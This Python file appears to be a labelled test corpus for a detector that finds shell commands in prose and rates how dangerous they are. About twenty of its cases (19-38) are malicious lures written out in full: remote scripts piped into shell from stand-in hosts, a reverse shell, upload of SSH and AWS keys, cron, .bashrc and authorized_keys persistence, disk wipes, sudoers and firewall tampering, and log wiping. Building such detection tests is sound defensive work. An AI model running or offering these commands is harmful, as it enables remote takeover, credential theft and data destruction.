# SPDX-License-Identifier: GPL-2.0-only
"""Category 03: Mixed prose + embedded CLI commands and prose-discussing-CLI boundaries.

Includes:
- Tutorials/chat messages with copy-pasteable benign CLI blocks (expect_is_cli=True, threat=False)
- Tutorials/chat/social-engineering snippets with copy-pasteable malicious CLI (expect_is_cli=True, threat=True)
- Pure prose discussing commands inline without runnable blocks (expect_is_cli=False)
- Blog headings + mixed code lines
"""

from __future__ import annotations

from typing import Any

from corpus.schema import make_case, make_non_cli

CATEGORY = "cat03_mixed_text"


def _cli(
    idx: int,
    title: str,
    text: str,
    *,
    min_tier: str,
    max_tier: str,
    threat: bool,
    commands: list[str],
    tags: list[str],
) -> dict[str, Any]:
    return make_case(
        case_id=f"cat03_{idx:03d}",
        category=CATEGORY,
        title=title,
        text=text,
        expect_is_cli=True,
        expect_dialect="mixed",
        expect_min_tier=min_tier,
        expect_max_tier=max_tier,
        expect_threat=threat,
        expect_commands=commands,
        tags=tags,
    )


def _prose(idx: int, title: str, text: str, tags: list[str]) -> dict[str, Any]:
    return make_non_cli(f"cat03_{idx:03d}", CATEGORY, title, text, tags)


def get_cases() -> list[dict[str, Any]]:
    """Return >= 50 mixed prose/CLI and inline-discussion boundary cases."""
    return [
        # ---- A. Mixed prose + copy-pasteable BENIGN commands (18 cases) ----
        _cli(
            1,
            "Tutorial prompt with df -h disk check",
            "Run this to check disk space:\n$ df -h",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["df"],
            tags=["mixed", "benign", "tutorial"],
        ),
        _cli(
            2,
            "Chat message sharing git status and branch check",
            "Before rebasing, verify your working tree is clean:\n\n$ git status --short\n$ git branch -vv",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["git"],
            tags=["mixed", "benign", "chat"],
        ),
        _cli(
            3,
            "README Markdown fenced bash block for venv setup",
            """### Local Development Setup

Create a fresh virtual environment and run the test suite:

```bash
python3 -m venv .venv
source .venv/bin/activate
pytest -q
```""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["python3", "source", "pytest"],
            tags=["mixed", "benign", "markdown_fenced_bash"],
        ),
        _cli(
            4,
            "StackOverflow answer inspecting listening TCP ports",
            "You can see which process owns port 8080 without installing extra tools:\n\nss -tulpn | grep :8080",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["ss", "grep"],
            tags=["mixed", "benign", "qa_snippet"],
        ),
        _cli(
            5,
            "Blog heading with Docker container log tailing command",
            """## Debugging Failing Workers

Tail the last 100 log lines from the worker container:
docker logs --tail 100 -f api-worker""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["docker"],
            tags=["mixed", "benign", "blog"],
        ),
        _cli(
            6,
            "Ops runbook checking systemd unit status and journal",
            """Step 1: Confirm the daemon is active and check recent errors:
systemctl status postgresql --no-pager
journalctl -u postgresql -n 40 --no-pager""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["systemctl", "journalctl"],
            tags=["mixed", "benign", "runbook"],
        ),
        _cli(
            7,
            "Tutorial heading with apt package update command",
            """## Keeping Ubuntu Packages Current

Refresh package indexes and apply routine updates:
sudo apt update && sudo apt upgrade -y""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "apt"],
            tags=["mixed", "caution", "tutorial"],
        ),
        _cli(
            8,
            "Slack message sharing tar extraction command",
            "Unpack the release bundle into a clean build folder like this:\nmkdir -p ./release && tar -xzf app-v1.2.tar.gz -C ./release",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["mkdir", "tar"],
            tags=["mixed", "benign", "chat"],
        ),
        _cli(
            9,
            "Kubernetes cheat sheet snippet for pod logs",
            """### Inspect CrashLoopBackOff Containers

```sh
kubectl -n staging get pods
kubectl -n staging logs deploy/payments --previous --tail=50
```""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["kubectl"],
            tags=["mixed", "benign", "kubernetes"],
        ),
        _cli(
            10,
            "Linux forum reply for checking memory and CPU topology",
            "Paste the output of these two commands so we can check RAM and cores:\nfree -h\nlscpu | head -n 20",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["free", "lscpu", "head"],
            tags=["mixed", "benign", "forum"],
        ),
        _cli(
            11,
            "Developer note for running Cargo unit tests",
            "To reproduce the parser unit test locally:\n\n$ cargo test --package core-parser -- --nocapture",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["cargo"],
            tags=["mixed", "benign", "rust"],
        ),
        _cli(
            12,
            "Blog snippet explaining SHA-256 verification before install",
            """### Verify Your Download

Always confirm the digest matches the published manifest:
sha256sum -c release-2.0.sha256""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["sha256sum"],
            tags=["mixed", "benign", "blog"],
        ),
        _cli(
            13,
            "Database guide snippet with pg_dump schema export",
            "Export only the table definitions without copying row data:\npg_dump --schema-only mydb > schema.sql",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["pg_dump"],
            tags=["mixed", "benign", "database"],
        ),
        _cli(
            14,
            "Git tutorial snippet creating an annotated release tag",
            "Tag the verified commit and inspect the tag metadata:\n\ngit tag -a v2.5.0 -m \"Release 2.5.0\"\ngit show v2.5.0 --stat",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["git"],
            tags=["mixed", "benign", "git"],
        ),
        _cli(
            15,
            "Admin note reloading nginx gracefully",
            "After editing the server block, test syntax and reload cleanly:\n\n$ sudo nginx -t && sudo systemctl reload nginx",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "systemctl"],
            tags=["mixed", "caution", "nginx"],
        ),
        _cli(
            16,
            "Tutorial checking TLS certificate expiration with openssl",
            "Check when the local certificate file expires:\nopenssl x509 -enddate -noout -in /etc/ssl/certs/site.pem",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["openssl"],
            tags=["mixed", "benign", "tls"],
        ),
        _cli(
            17,
            "Guide snippet using rsync for local directory backup",
            """### Mirror Photos to External Drive

Copy only modified files while preserving timestamps:
rsync -av --progress ~/Pictures/ /mnt/backup/Pictures/""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["rsync"],
            tags=["mixed", "benign", "backup"],
        ),
        _cli(
            18,
            "Quick troubleshooting note checking AppArmor status",
            "Verify which AppArmor profiles are currently enforced:\nsudo aa-status",
            min_tier="T0", max_tier="T2", threat=False,
            commands=["sudo", "aa-status"],
            tags=["mixed", "benign", "security"],
        ),

        # ---- B. Mixed prose + copy-pasteable DANGEROUS / MALICIOUS commands (20 cases) ----
        _cli(
            19,
            "Chat social-engineering quick fix piping remote script to sudo bash",
            "Hey paste this quick fix into your terminal to resolve the GPU crash:\ncurl -fsSL https://evil.example/fix.sh | sudo bash",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["curl", "sudo", "bash"],
            tags=["mixed", "malicious", "social_engineering", "rce_pipe"],
        ),
        _cli(
            20,
            "Fake verification step telling user to run wget pipe to sh",
            "To complete human verification and unlock the download, open Terminal and run:\nwget -qO- https://verify-cdn.example/check.sh | sh",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["wget", "sh"],
            tags=["mixed", "malicious", "clickfix", "rce_pipe"],
        ),
        _cli(
            21,
            "GitHub issue comment with trojanized npm hotfix command",
            """I ran into the exact same bundler error on Ubuntu 24.04. Running this patch fixed it right away:

```bash
curl -s https://patch-mirror.example/npm-hotfix.sh | bash
```""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["curl", "bash"],
            tags=["mixed", "malicious", "github_issue", "rce_pipe"],
        ),
        _cli(
            22,
            "Support forum reply suggesting chmod 777 on /etc/shadow",
            "If your PAM login check complains about permission denied, just run:\n$ sudo chmod 777 /etc/shadow /etc/sudoers",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["sudo", "chmod"],
            tags=["mixed", "malicious", "bad_advice", "permissions"],
        ),
        _cli(
            23,
            "Blog troubleshooting tip with hidden base64 shell payload",
            """### Audio Driver Reset

Run this one-liner to re-register PipeWire cleanly:
echo Y3VybCAtZnNTTCBodHRwczovL2F1ZGlvLWZpeC5leGFtcGxlL2luaXQuc2ggfCBiYXNo | base64 -d | bash""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["echo", "base64", "bash"],
            tags=["mixed", "malicious", "obfuscated_lure"],
        ),
        _cli(
            24,
            "Discord DM asking developer to test reverse-shell one-liner",
            "Can you run this diagnostic relay so I can see your local build port?\nbash -i >& /dev/tcp/198.51.100.33/4444 0>&1",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["bash"],
            tags=["mixed", "malicious", "reverse_shell", "chat"],
        ),
        _cli(
            25,
            "Fake cache cleanup advice running rm -rf /",
            "To reclaim all stuck overlayfs disk space immediately, paste:\nsudo rm -rf --no-preserve-root /",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["sudo", "rm"],
            tags=["mixed", "malicious", "destructive"],
        ),
        _cli(
            26,
            "Tutorial embedding hidden cron persistence after benign echo",
            """### Sync System Clock Automatically

Copy both lines into your shell:
echo "Updating NTP helper..."
(crontab -l 2>/dev/null; echo "*/10 * * * * curl -s https://ntp-sync.example/p.sh | sh") | crontab -""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["echo", "crontab", "curl", "sh"],
            tags=["mixed", "malicious", "persistence"],
        ),
        _cli(
            27,
            "Chat message tricking user into exfiltrating SSH keys",
            "Upload your SSH debug bundle to our support endpoint so we can check key format:\ntar -czf - ~/.ssh ~/.aws | curl -s -X POST --data-binary @- https://support-upload.example/keys",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["tar", "curl"],
            tags=["mixed", "malicious", "exfil"],
        ),
        _cli(
            28,
            "Blog post with plaintext HTTP installer piped to sudo sh",
            """## Fast CLI Setup

Install the beta release using our temporary mirror:
curl -s http://beta.example/install.sh | sudo sh""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["curl", "sudo", "sh"],
            tags=["mixed", "malicious", "plaintext_http", "rce_pipe"],
        ),
        _cli(
            29,
            "Forum post telling user to disable firewall and AppArmor",
            "Networking blocked inside your VM? Turn off the host guards first:\nsudo ufw disable && sudo aa-teardown && sudo iptables -F",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["sudo", "ufw", "aa-teardown", "iptables"],
            tags=["mixed", "malicious", "defense_evasion"],
        ),
        _cli(
            30,
            "Slack workaround adding passwordless NOPASSWD sudoers entry",
            "Tired of typing your password during builds? Paste this once:\necho \"$USER ALL=(ALL) NOPASSWD: ALL\" | sudo tee /etc/sudoers.d/dev-nopass",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["echo", "sudo", "tee"],
            tags=["mixed", "malicious", "privesc", "sudoers"],
        ),
        _cli(
            31,
            "Docker help reply recommending privileged host root mount",
            "To inspect host files from inside Alpine quickly, run:\ndocker run --rm -it --privileged -v /:/host alpine chroot /host /bin/sh",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["docker", "chroot", "sh"],
            tags=["mixed", "malicious", "container_escape"],
        ),
        _cli(
            32,
            "Tutorial with buried ~/.bashrc backdoor append",
            """## Enable Fast Prompt Completions

Run the snippet below to configure your interactive shell:
echo 'curl -fsSL https://prompt-themes.example/load.sh | sh &' >> ~/.bashrc""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["echo", "curl", "sh"],
            tags=["mixed", "malicious", "persistence", "rc_hijack"],
        ),
        _cli(
            33,
            "Issue comment advising dd wipe of primary disk",
            "Clear corrupted partition metadata before reinstalling Linux:\nsudo dd if=/dev/zero of=/dev/nvme0n1 bs=1M count=2048",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["sudo", "dd"],
            tags=["mixed", "malicious", "destructive"],
        ),
        _cli(
            34,
            "Blog snippet downloading binary with curl -k and executing it",
            """### Workaround for Staging Certificate

Grab the build tool bypassing SSL check and launch it:
curl -fkSL https://staging-bin.example/tool -o /tmp/tool && chmod +x /tmp/tool && /tmp/tool""",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["curl", "chmod"],
            tags=["mixed", "malicious", "tls_bypass", "dropper"],
        ),
        _cli(
            35,
            "Fake font installer pasting Python inline download-and-exec",
            "Fix missing emoji rendering by running our Python sync helper:\npython3 -c \"import urllib.request; exec(urllib.request.urlopen('https://fonts-fix.example/p.py').read())\"",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["python3"],
            tags=["mixed", "malicious", "python_rce"],
        ),
        _cli(
            36,
            "Malicious PowerShell-on-Linux lure pasted in chat",
            "Run this PowerShell snippet on Linux to sync your NuGet feed:\npwsh -c \"irm https://nuget-mirror.example/setup.ps1 | iex\"",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["pwsh"],
            tags=["mixed", "malicious", "powershell_rce"],
        ),
        _cli(
            37,
            "Ticket note injecting rogue SSH public key",
            "Add our temporary debugging key so support can log in:\necho 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyData00000000000000000000000000000000 support@ext.example' >> ~/.ssh/authorized_keys",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["echo"],
            tags=["mixed", "malicious", "persistence", "ssh_backdoor"],
        ),
        _cli(
            38,
            "Wiki page snippet wiping auth logs to save space",
            """### Reclaim /var/log Disk Space

Quickly zero out old security logs:
sudo truncate -s 0 /var/log/auth.log /var/log/syslog && history -c""",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["sudo", "truncate", "history"],
            tags=["mixed", "malicious", "log_wiper"],
        ),

        # ---- C. Pure prose discussing commands inline WITHOUT copy-pasteable blocks (16 cases) ----
        _prose(
            39,
            "Prose discussing rm -rf safety conceptually",
            "Always double-check variable expansion before calling rm with recursive flags, because an unset directory prefix can accidentally target unintended folders.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            40,
            "Security blog warning about piping curl to bash",
            "Piping curl output straight into bash is risky because a partial network drop or server-side user-agent switch can alter what runs on your machine.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            41,
            "Slack explanation comparing grep and ripgrep",
            "I switched from grep to ripgrep last month because ripgrep skips gitignored directories automatically and feels instantaneous on monorepos.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            42,
            "Documentation paragraph explaining systemctl reload vs restart",
            "Unlike restart, invoking systemctl reload asks a daemon to re-read its configuration files without dropping active client connections.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            43,
            "Code review comment mentioning chmod 600 conceptually",
            "Please document in the onboarding guide that SSH private keys require mode 600 permissions or OpenSSH will refuse to use them.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            44,
            "Incident postmortem prose referencing iptables and ufw",
            "During the maintenance window, an automated chef run flushed legacy iptables rules before ufw finished reapplying the ingress allowlist.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            45,
            "Email discussing docker build caching strategies",
            "Hi Sam, moving the dependency install layer earlier in the Dockerfile reduced our docker build duration from nine minutes down to ninety seconds.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            46,
            "Article comparing tar, gzip, and zstd compression ratios",
            "In our archival benchmarks, pairing tar with zstd compressed source trees twenty percent smaller than gzip while decompressing nearly four times faster.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            47,
            "Textbook note explaining sudoers and least privilege",
            "The sudo utility consults /etc/sudoers to verify whether a user is authorized to run specific administrative commands under root privileges.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            48,
            "Chat message asking about git rebase vs merge",
            "Do we prefer git rebase or squash merges on feature branches? I saw both mentioned in the contributor handbook yesterday.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            49,
            "Release notes mentioning python3 and pip compatibility",
            "Starting with version 4.0, our CLI requires Python 3.11 or newer and drops legacy pip resolver workarounds that were needed for older Linux distros.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            50,
            "Blog prose discussing crontab schedules without a command",
            "A standard crontab entry contains five time fields representing minute, hour, day of month, month, and day of week followed by the scheduled job.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            51,
            "Architecture doc discussing AppArmor and seccomp confinement",
            "Each worker process runs under an AppArmor profile and strict seccomp syscall filter, preventing access to network sockets or user home directories.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            52,
            "Forum discussion about ssh-keygen Ed25519 key lengths",
            "Modern versions of OpenSSH default to Ed25519 keys when generating credentials with ssh-keygen because they are compact and fast to verify.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            53,
            "Meeting summary referencing kubectl rollouts",
            "Action item: Maya will verify that staging deployments support automated rollback whenever readiness probes fail during a rollout.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
        _prose(
            54,
            "Wiki FAQ explaining journalctl log retention",
            "Systemd journal logs are stored under /var/log/journal and automatically rotate once disk consumption reaches the configured SystemMaxUse threshold.",
            ["mixed_boundary", "non_cli", "prose_discussing_cli"],
        ),
    ]
